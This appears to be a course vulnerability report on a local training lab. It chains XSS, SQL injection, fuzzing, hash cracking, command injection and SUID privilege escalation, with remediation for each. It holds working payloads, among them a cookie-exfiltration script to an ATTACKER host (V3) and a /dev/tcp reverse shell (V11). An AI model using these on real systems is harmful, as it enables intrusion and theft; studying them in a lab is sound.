# Vulnerability Report — Karvon Logistics Lab

11 working vulnerabilities, covering every required category. Each entry lists
the type, exact location, severity, a reproducible proof of concept, the impact,
and remediation.

Examples below use the host IP `127.0.0.1` with a `Host` header, which is exactly
how fuzzing tools reach the lab. From a browser, add the hosts entries and use
the real domain names instead.

> 📸 **Screenshots:** add one screenshot per vulnerability where marked
> `[screenshot]`. Capture the browser/terminal showing the payload and the
> result (flag, alert box, or command output).

### Category coverage

| Required category | Covered by |
|---|---|
| Information Gathering / Recon | V1 (backup), V6 (debug leak) |
| Content Discovery / Fuzzing | V7 (vhost), V6 (parameter) |
| JavaScript Deobfuscation | V8 |
| Cross-Site Scripting (XSS) | V2 (DOM), V3 (Stored), V4 (Reflected) |
| SQL Injection | V5 (auth bypass), V9 (UNION) |
| Command Injection | V11 |
| Weak/default credentials + info disclosure (bonus) | V10, V1, V6 |

---

## V1 — Exposed backup file via robots.txt (Information Disclosure)

- **Type:** Information Gathering / sensitive file exposure
- **Location:** `www.karvon.local` → `/robots.txt` → `/backup/config.php.bak`
- **Severity:** Medium

**PoC**
```bash
curl -s -H 'Host: www.karvon.local' http://127.0.0.1/robots.txt
# Disallow: /backup/   ← points at a directory that should not be public

curl -s -H 'Host: www.karvon.local' http://127.0.0.1/backup/config.php.bak
```
The filename is also discoverable by content fuzzing:
```bash
ffuf -u http://127.0.0.1/backup/FUZZ -H 'Host: www.karvon.local' \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-files.txt
```
Flag: `KARVON{exposed_backup_in_robots}`. [screenshot]

**Impact:** `robots.txt` leaks a sensitive path; the leftover backup exposes an
old config file with (decommissioned) credentials and internal notes.

**Remediation:** never store backups in the web root; don't list sensitive paths
in `robots.txt` (it is a roadmap for attackers); restrict access to archive files.

---

## V2 — DOM-based XSS in the quote calculator

- **Type:** Cross-Site Scripting (DOM-based)
- **Location:** `www.karvon.local` → `/calc.html`, `from` / `to` query params
- **Severity:** Medium

The page's JavaScript reads the URL query and writes it into the page with
`innerHTML`, with no sanitization (sink in `prefill()`):
```js
document.getElementById('quote').innerHTML =
  'Shared route: <b>' + (from || '?') + '</b> → ...';
```

**PoC** — open in a browser:
```
http://www.karvon.local/calc.html?from=<img src=x onerror=alert(document.domain)>
```
An alert box with `www.karvon.local` fires, entirely client-side. [screenshot]

**Flag — steal the session cookie.** `www` sets a non-HttpOnly `session` cookie,
so the XSS can read it:
```
http://www.karvon.local/calc.html?from=<img src=x onerror=alert(document.cookie)>
```
Flag: `KARVON{dom_xss_c00kie_st34l}`. [screenshot]

**Impact:** attacker-controlled script runs in a victim's browser via a crafted
link, and can exfiltrate the victim's session cookie (session theft).

**Remediation:** never pass untrusted input to `innerHTML`; use `textContent`
or create text nodes; encode output for the HTML context.

---

## V3 — Stored XSS in blog comments

- **Type:** Cross-Site Scripting (Stored / persistent)
- **Location:** `blog.karvon.local` → comment form (`author`, `body`)
- **Severity:** High

Comments are stored and later rendered raw (`echo $row['body'];`), so a script
persists and runs for **every** visitor.

**PoC — steal the session cookie.** The blog sets a non-HttpOnly `session`
cookie. Post a comment whose body is:
```html
<script>alert(document.cookie)</script>
```
Reload the blog — it runs for anyone who views the page and reveals the cookie.
Flag: `KARVON{stored_xss_c00kie_st34l}` (the `session` cookie). [screenshot]

A real attacker would exfiltrate instead of alert:
```html
<script>new Image().src='http://ATTACKER/?c='+document.cookie</script>
```

**Impact:** persistent compromise of every visitor, including staff — the most
dangerous XSS variant. Any visitor's session cookie can be stolen.

**Remediation:** HTML-encode all user content on output
(`htmlspecialchars($row['body'], ENT_QUOTES)`); add a Content-Security-Policy.

---

## V4 — Reflected XSS in blog search

- **Type:** Cross-Site Scripting (Reflected)
- **Location:** `blog.karvon.local` → `/?q=` (search term echoed raw)
- **Severity:** Medium

**PoC** — in a browser:
```
http://blog.karvon.local/?q=<script>alert(document.cookie)</script>
```
The search term is reflected into the page unencoded and executes, revealing the
blog's non-HttpOnly cookies. Flag: `KARVON{reflected_xss_c00kie_st34l}` (the
`tracker` cookie). [screenshot]

**Impact:** script execution via a crafted link sent to a victim; the victim's
session cookie can be stolen.

**Remediation:** encode the reflected value with `htmlspecialchars()`; same
context-aware output encoding as V3.

---

## V5 — SQL Injection: authentication bypass (Customer Portal)

- **Type:** SQL Injection (auth bypass)
- **Location:** `portal.karvon.local` → login form (`username`, `password`)
- **Severity:** High

The login query concatenates input directly:
```php
"SELECT ... WHERE username = '$u' AND password = '$p' LIMIT 1"
```

**PoC**
```bash
curl -H 'Host: portal.karvon.local' \
  --data-urlencode "username=' OR '1'='1' -- -" \
  --data-urlencode "password=x" http://127.0.0.1/
```
Logs in as the first customer without a valid password. Flag on the dashboard:
`KARVON{sqli_auth_bypass_portal}`. [screenshot]

**Impact:** full authentication bypass; access to any customer account.

**Remediation:** use parameterized queries / prepared statements; never build SQL
by string concatenation; hash + verify passwords server-side.

---

## V6 — Hidden debug parameter (Information Disclosure via fuzzing)

- **Type:** Content Discovery (parameter fuzzing) → Information Disclosure
- **Location:** `track.karvon.local` → `/?debug=1`
- **Severity:** Medium

A hidden `debug` parameter, linked nowhere, exposes internal diagnostics.

**PoC**
```bash
# discover the parameter
ffuf -u 'http://127.0.0.1/?FUZZ=1' -H 'Host: track.karvon.local' \
  -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -mr 'KARVON{'
# exploit
curl -H 'Host: track.karvon.local' 'http://127.0.0.1/?ref=KRV1001&debug=1'
```
Flag: `KARVON{hidden_debug_param_exposed}`. [screenshot]

**Impact:** leaks internal hostnames, build info and diagnostics useful for
further attacks.

**Remediation:** remove debug switches from production builds; gate diagnostics
behind authentication and environment flags.

---

## V7 — Hidden virtual host (vhost / subdomain discovery)

- **Type:** Information Gathering / Content Discovery (vhost fuzzing)
- **Location:** `staging.karvon.local` (also `api`, `ops`) — not advertised anywhere
- **Severity:** Medium

Several services are reachable only if you know the `Host`. They are found by
fuzzing the `Host` header against the server IP.

**PoC**
```bash
ffuf -u http://127.0.0.1/ -H 'Host: FUZZ.karvon.local' \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fc 302
# reveals: www, blog, portal, track, staging, api, ops
```
[screenshot of ffuf output showing staging/api/ops]

**Impact:** exposes internal/forgotten services (staging dashboard, internal API,
staff console) that were assumed hidden — the entry point of the attack chain.

**Remediation:** don't rely on obscurity; require authentication / network
restrictions (VPN, allow-list) for internal vhosts; decommission staging sites.

---

## V8 — JavaScript Deobfuscation: leaked API endpoint & key

- **Type:** JavaScript Deobfuscation / hard-coded secret
- **Location:** `staging.karvon.local` → `/assets/app.js`
- **Severity:** High

The staging dashboard ships an obfuscated loader that hides the backend API
base, endpoint and key as base64 strings in a string array.

**PoC**
```bash
curl -s -H 'Host: staging.karvon.local' http://127.0.0.1/assets/app.js
# decode the base64 strings in the _0x4b2a array:
echo 'a3J2X2xpdmVfOGYyYTljM2U3YjFkNDA2Zg==' | base64 -d   # -> krv_live_8f2a9c3e7b1d406f
```
Recovered: API `http://api.karvon.local/api/v2/shipments`, header
`X-Api-Key: krv_live_8f2a9c3e7b1d406f`. [screenshot]

**Impact:** a client-side secret grants access to a protected internal API — the
next link in the chain.

**Remediation:** never ship secrets to the client; obfuscation is not security;
keep API keys server-side and scope/rotate them.

---

## V9 — UNION-based SQL Injection (Shipment API)

- **Type:** SQL Injection (UNION-based, data exfiltration)
- **Location:** `api.karvon.local` → `/api/v2/shipments?ref=` (needs the V8 key)
- **Severity:** Critical

The `ref` parameter is concatenated into the query. Four columns are returned,
so a 4-column UNION extracts arbitrary data.

**PoC (manual)**
```bash
curl -s -H 'Host: api.karvon.local' -H 'X-Api-Key: krv_live_8f2a9c3e7b1d406f' \
  --get http://127.0.0.1/api/v2/shipments \
  --data-urlencode "ref=z' UNION SELECT username,pass_md5,role,'x' FROM staff_users-- -"
# -> d.karimov : edd7b161ef6b97f3802683e0bce187db : ops-engineer
```
**PoC (sqlmap)**
```bash
sqlmap -u "http://api.karvon.local/api/v2/shipments?ref=KRV1001" \
  --headers="X-Api-Key: krv_live_8f2a9c3e7b1d406f" --dump -T staff_users --batch
```
[screenshot of dumped staff_users]

**Impact:** full read of the API database, including staff password hashes.

**Remediation:** parameterized queries; least-privilege DB user (already
SELECT-only here); don't store unsalted MD5 — use bcrypt/argon2.

---

## V10 — Weak credentials (Ops console)

- **Type:** Weak / crackable credentials
- **Location:** `ops.karvon.local` → login (`d.karimov`)
- **Severity:** High

The staff MD5 hash from V9 is unsalted and the password is weak, so it cracks
instantly against a standard wordlist.

**PoC**
```bash
echo 'edd7b161ef6b97f3802683e0bce187db' > h.txt
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt h.txt
# -> silkroad
```
Login `d.karimov : silkroad` at `ops.karvon.local`. [screenshot]

**Impact:** authenticated access to the internal staff operations console.

**Remediation:** enforce strong password policy + MFA; store passwords with a
slow salted hash (bcrypt/argon2); monitor for credential reuse.

---

## V11 — OS Command Injection → foothold RCE (Ops console) ⭐ chain finale

- **Type:** OS Command Injection (Remote Code Execution)
- **Location:** `ops.karvon.local` → `/ping`, `host` field (auth required)
- **Severity:** Critical

The "warehouse connectivity check" passes `host` straight to a shell command
with no filtering, so any shell metacharacter injects a command. Code runs as
the low-privilege user `appuser` — this is the **foothold**, not root.

**PoC — read the user flag**
```bash
# authenticate (cookie jar)
curl -s -c c.txt -H 'Host: ops.karvon.local' \
  -d 'username=d.karimov&password=silkroad' http://127.0.0.1/login
# inject:
curl -s -b c.txt -H 'Host: ops.karvon.local' \
  --data-urlencode 'host=127.0.0.1; cat /home/appuser/user.txt' http://127.0.0.1/ping
# arbitrary commands:
curl -s -b c.txt -H 'Host: ops.karvon.local' \
  --data-urlencode 'host=x; id; uname -a' http://127.0.0.1/ping
```
User flag: `KARVON{f00th0ld_0n_0ps_v1a_cmd_1nj3ct10n}` (as `appuser`). [screenshot]

**PoC — upgrade to a reverse shell** with the standard one-liner (replace
`ATTACKER_IP`):
```bash
# attacker listener:
nc -lvnp 4444
# in the ops panel "host" field (or via curl):
host=127.0.0.1; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```
You get an interactive shell as `appuser`. [screenshot]

> On the lab network, `ATTACKER_IP` is your VPN (`tun0`) address. Testing locally,
> it's the opsnet gateway (`docker network inspect karvon-lab_opsnet`). The HTTP
> request stays open while the shell is live — that's expected.

**Impact:** arbitrary command execution on the server as a service account.

**Remediation:** never pass user input to a shell; use `subprocess` with an
argument list and no `shell=True`; validate against a strict allow-list.

---

## V12 — Privilege Escalation: SUID misconfiguration (`find`) → root

> ⚠️ **Scope note:** privilege escalation is beyond the course's required topic
> list (which caps at Command Injection). It is included as a **bonus
> post-exploitation stage** for realism and portfolio value. All of the
> required, in-scope vulnerabilities are V1–V11; this does not replace any of
> them. Mark it clearly as a bonus if submitting for grading.

- **Type:** Local Privilege Escalation (SUID misconfiguration, GTFOBins)
- **Location:** `ops` container — `/usr/bin/find` has the SUID bit set
- **Severity:** High (local, post-foothold)

From the foothold shell, enumerate SUID binaries and spot `find`:
```bash
find / -perm -4000 -type f 2>/dev/null     # -> /usr/bin/find (plus normal su/passwd)
```
A SUID `find` runs its `-exec` children as root (see GTFOBins). Read the root flag
directly, or pop a root shell:
```bash
# read the root flag as root:
find /etc/hostname -exec cat /root/root.txt \;
# or a full interactive root shell:
find /etc/hostname -exec /bin/sh -p \; -quit
id    # -> euid=0(root)
```
Root flag: `KARVON{k4rv0n_k0rd1m_tuy4l4r1_b0zl4b_k3l4r}`. [screenshot]

> Through the web shell (no TTY) use the non-interactive form:
> `host=x; find /etc/hostname -exec cat /root/root.txt \;`

**Impact:** full root on the ops container. Contained at the Docker level: no
`--privileged`, no docker socket, no host mounts, and resource limits — so root
*inside* the container is not root on the host.

**Remediation:** never set SUID on general-purpose binaries like `find`; audit
SUID binaries (`find / -perm -4000`); drop unnecessary privileges; use
`no-new-privileges` where SUID is not required.
